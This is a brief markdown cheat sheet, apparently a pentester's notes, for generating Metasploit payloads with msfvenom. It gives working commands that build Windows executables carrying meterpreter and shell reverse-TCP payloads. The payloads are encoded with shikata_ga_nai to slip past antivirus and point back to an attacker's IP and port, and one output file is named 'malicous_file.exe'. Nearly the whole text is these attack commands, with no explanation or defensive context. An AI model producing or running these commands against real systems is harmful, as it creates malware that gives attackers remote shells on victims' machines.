# start msfdb 
     msfdb init
     msfdb start
# msfvenom Cheatsheet.md
      export lhost=1.1.1.1 ;// our local ip
      export lport=4446 ;// use a different port!
      msfvenom -p windows/meterpreter/reverse_tcp LHOST=$lhost LPORT=$lport -e x86/shikata_ga_nai -f exe -o reverse.exe

## Examples
      msfvenom -p windows/shell_reverse_tcp LHOST=local_IP LPORT=443 -e x86/shikata_ga_nai -f exe -o malicous_file.exe

https://gist.github.com/ninp0/efd3f374725fba0427edfe63ca4953f1

